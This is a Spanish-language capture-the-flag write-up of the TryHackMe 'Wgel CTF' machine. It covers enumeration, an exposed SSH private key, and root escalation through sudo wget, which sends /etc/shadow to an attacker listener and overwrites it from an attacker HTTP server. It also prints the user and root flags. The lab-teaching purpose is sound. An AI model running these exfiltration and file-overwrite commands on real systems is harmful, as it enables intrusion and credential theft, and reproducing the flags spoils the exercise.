---
layout: writeup
title: Wgel CTF - TryHackMe
excerpt: "Para resolver Wgel CTF se realizó un reconocimiento inicial identificando servicios SSH y HTTP. Durante la enumeración se descubrió un archivo sensible expuesto en el servidor web que contenía una clave privada SSH, permitiendo el acceso al sistema. Finalmente, se escalaron privilegios aprovechando permisos sudo sobre el binario wget, lo que permitió modificar el archivo /etc/shadow y obtener acceso como root."
date: 2026-04-18
classes: wide
header:
  teaser: /assets/images/thm-writeup-wgelctf/wgelctf_logo.png
  teaser_home_page: true
  icon: /assets/images/tryhackme.png
categories:
  - TryHackMe
tags:
  - Linux
  - Information Disclosure
  - SSH
  - File Exposure
  - Sudo
  - Wget
---

![Logo Máquina Wgel CTF](/assets/images/thm-writeup-wgelctf/wgelctf_logo.png)

Para resolver Wgel CTF se realizó un reconocimiento inicial identificando servicios SSH y HTTP. Durante la enumeración se descubrió un archivo sensible expuesto en el servidor web que contenía una clave privada SSH, permitiendo el acceso al sistema. Finalmente, se escalaron privilegios aprovechando permisos `sudo` sobre el binario `wget`, lo que permitió modificar el archivo `/etc/shadow` y obtener acceso como `root`.

## Reconocimiento

Primero, realizamos un escaneo con Nmap para descubrir los puertos y servicios que están expuestos en la máquina.

```bash
nmap -p- --open -sVC --min-rate 5000 -n -Pn <IP victima>
```

![Escaneo puertos Nmap](/assets/images/thm-writeup-wgelctf/scanPorts.png)

Como podemos ver, nos ha reportado varios puertos abiertos: el puerto 22 ***SSH*** y el puerto 80 servidor ***Apache***.

## Enumeración

Una vez hemos comprobado qué puertos están abiertos y que se está ejecutando en ellos, vamos a indagar más.

Primero, el puerto 22 SSH es un protocolo que nos permite entablar una conexión remota con la máquina víctima proporcionándonos una shell, pero no podemos acceder ya que necesitamos credenciales válidas.

Después, está el puerto 80 servidor Apache al que accederemos mediante el navegador. Nos muestra una página por defecto de Apache2.

```
http://<IP victima>/
```

![Acceso servidor Apache](/assets/images/thm-writeup-wgelctf/accesoServerApache.png)

Si vemos su código fuente, podemos ver un comentario hacia una persona llamada `jessie`, puede ser un usuario de la máquina víctima.

![Código Fuente Página Principal](/assets/images/thm-writeup-wgelctf/códigoFuentePaginaPrincipal.png)

Para analizar más en detalle, vamos a hacer descubrimientos de directorios en el servidor. Para ello, utilizaremos la herramienta Gobuster que nos reportará que directorios válidos podemos acceder.

```bash
gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://<IP victima>/ -t 100 -r
```

![Enumerar Gobuster servidor Apache](/assets/images/thm-writeup-wgelctf/gobusterServerApache.png)

Nos ha reportado un directorio accesible: `/sitemap`. Al acceder al directorio `/sitemap`, podemos ver que se trata de una página web en desarrollo que utiliza ***Unapp Template***.

```
http://<IP victima>/sitemap/
```

![Directorio Sitemap Apache](/assets/images/thm-writeup-wgelctf/directorioSitemapApache.png)

Parece que no tenemos mucha información, vamos a hacer descubrimientos de directorios/archivos en dicho sitio web (`/sitemap`), para ver si podemos encontrar algo más que nos ayude a comprometer la máquina. Para ello, utilizaremos nuevamente la herramienta Gobuster.

```bash
gobuster dir -w /usr/share/wordlists/dirb/common.txt -u http://<IP victima>/sitemap -t 100
```

![Enumerar Gobuster Directorio Sitemap servidor Apache](/assets/images/thm-writeup-wgelctf/gobusterSitemapServerApache.png)

Nos ha reportado varios directorios accesibles, pero el más destacable es: `/.ssh`. Al acceder al directorio `/.ssh`, podemos ver un archivo llamado `id_rsa`. 

```
http://<IP victima>/sitemap/.ssh
```

![Directorio SSH Apache](/assets/images/thm-writeup-wgelctf/directorioSSHApache.png)

Se trata de una clave privada que permite autenticación por clave en el servicio SSH.

```
http://<IP victima>/sitemap/.ssh/id_rsa
```

![Archivo Rsa Apache](/assets/images/thm-writeup-wgelctf/archivoRsaApache.png)

## Explotación

Teniendo todos los datos que hemos enumerado en la fase anterior, vamos a intentar acceder al sistema mediante el servicio SSH.

Primero, vamos a almacenar la clave privada en nuestro directorio para más tarde utilizarla.

![Almacenar Clave Privada](/assets/images/thm-writeup-wgelctf/almacenarClavePrivada.png)

Antes de todo, vamos a darles permisos a dicha clave privada, ya que si no tiene los permisos correctos no podremos acceder.

```bash
chmod 600 id_rsa
```

![Permisos RSA](/assets/images/thm-writeup-wgelctf/permisosRSA.png)

Luego, ya podemos acceder con dicho usuario (`jessie`) y la clave privada (`id_rsa`) que hemos obtenido por el servicio SSH.

```bash
ssh -i id_rsa jessie@<IP victima>
```

![Acceso SSH](/assets/images/thm-writeup-wgelctf/accesoSSH.png)

Por último, podemos obtener la flag del usuario (`057c67131c3d5e42dd5cd3075b198ff6`) que se encuentra en su directorio personal en la carpeta `Documents/`.

```bash
cat Documents/user_flag.txt
```

![Flag User](/assets/images/thm-writeup-wgelctf/flagUser.png)

## Post-explotación

Ahora que tenemos acceso a la máquina víctima, solo debemos de elevar privilegios hacia el usuario `root`. 

Analizando un poco más la máquina, podemos ver que tenemos dos permisos de `sudo`: permisos completos pero no tenemos la contraseña de nuestro usuario y permisos para ejecutar `/usr/bin/wget`, todo esto se ejecuta con el usuario `root`.

```bash
sudo -l
```

![Sudo Permisos](/assets/images/thm-writeup-wgelctf/sudoPermisos.png)

Para escalar privilegios hasta `root`, vamos a aprovechar que dicho usuario puede ejecutar el binario `/usr/bin/wget`. En la página ***GTFOBins***, podemos encontrar diferentes payloads para ejecutar con permisos `sudo`.

```
https://gtfobins.org/
```

![GTFOBins Payload Upload](/assets/images/thm-writeup-wgelctf/gtfobinsPayloadUpload.png)

![GTFOBins Payload Download](/assets/images/thm-writeup-wgelctf/gtfobinsPayloadDownload.png)

Como podemos ver, este permiso `sudo` sobre el binario `/usr/bin/wget` nos permite tanto enviar el contenido de cualquier archivo como el sobreescribir dicho archivo de la máquina víctima. Esto es posible ya que `wget` puede realizar peticiones HTTP tanto enviando datos (***POST***) como descargando contenido, lo que permite exfiltrar y sobrescribir archivos en el sistema.

Para ello, primero vamos a obtener el contenido del archivo `/etc/shadow` para modificarlo y cambiar el hash de la contraseña del usuario `jessie`.

Con la herramienta `netcat`, solo debemos de ponernos en escucha por el puerto 4444 en nuestra máquina atacante.

```bash
nc -lvnp 4444
```

![Netcat Escuchando Archivo Shadow](/assets/images/thm-writeup-wgelctf/netcatEscuchandoArchivoShadow.png)

Una vez tenemos la herramienta netcat escuchando por el puerto 4444, ejecutamos dicho payload de Upload para que envíe dicho contenido del archivo `/etc/shadow` hacia nuestra máquina atacante.

```bash
sudo /usr/bin/wget --post-file=/etc/shadow <IP atacante>:4444
```

![Ejecutar Payload Upload Wget](/assets/images/thm-writeup-wgelctf/ejecutarPayloadUploadWget.png)

Como podemos ver, nos ha proporcionado el contenido del archivo especificado correctamente, y dicho contenido lo guardamos correctamente en el archivo `shadow` (copiar y pegar).

![Netcat Contenido Shadow](/assets/images/thm-writeup-wgelctf/netcatContenidoShadow.png)

![Contenido Shadow](/assets/images/thm-writeup-wgelctf/contenidoShadow.png)

Creamos la nueva contraseña hasheada mediante la herramienta `openssl`. La nueva contraseña será una sencilla para no complicarnos mucho (`password`).

```bash
openssl passwd -6 -salt 'salt' 'password'
```

![Hash Nueva Password](/assets/images/thm-writeup-wgelctf/hashNuevaPassword.png)

Modificamos el archivo `shadow` para que contenga la nueva contraseña hasheada en el usuario `jessie`.

```bash
nano shadow
```

![Archivo Shadow Nuevo Hash](/assets/images/thm-writeup-wgelctf/archivoShadowNuevoHash.png)

Por último, solo nos falta compartir dicho archivo hacia la máquina víctima mediante un servidor HTTP montado en python3.

```bash
python3 -m http.server 80
```

![Python3 HTTP](/assets/images/thm-writeup-wgelctf/python3HTTP.png)

En la máquina víctima, nos descargamos dicho archivo con el payload Upload del binario `/usr/bin/wget` y lo redirigimos hacia el archivo `/etc/shadow` para que se apliquen los cambios de contraseña.

```bash
sudo /usr/bin/wget http://<IP atacante>/shadow -O /etc/shadow
```

![Ejecutar Payload Download Wget](/assets/images/thm-writeup-wgelctf/ejecutarPayloadDownloadWget.png)

![Python3 Petición HTTP](/assets/images/thm-writeup-wgelctf/python3PeticionHTTP.png)

Luego, vamos a obtener una shell con permisos `root` mediante `sudo` y proporcionando la nueva contraseña que hemos modificado anteriormente (`password`).

```bash
sudo /bin/bash
```

![Shell Root](/assets/images/thm-writeup-wgelctf/shellRoot.png)

Por último, podemos obtener la flag de root (`b1b968b37519ad1daa6408188649263d`) del archivo `root_flag.txt` en su directorio personal.

```bash
cat /root/root_flag.txt
```

![Flag Root](/assets/images/thm-writeup-wgelctf/flagRoot.png)

## Conclusión

En esta máquina se observa una exposición de información sensible a través del servidor web, permitiendo obtener una clave privada SSH y acceder al sistema sin necesidad de credenciales tradicionales.

Una vez dentro, la escalada de privilegios se logra mediante el abuso de permisos sudo sobre el binario `wget`, lo que permite tanto la exfiltración como la sobrescritura de archivos críticos como `/etc/shadow`. Esto posibilita modificar credenciales del sistema y obtener acceso como `root`.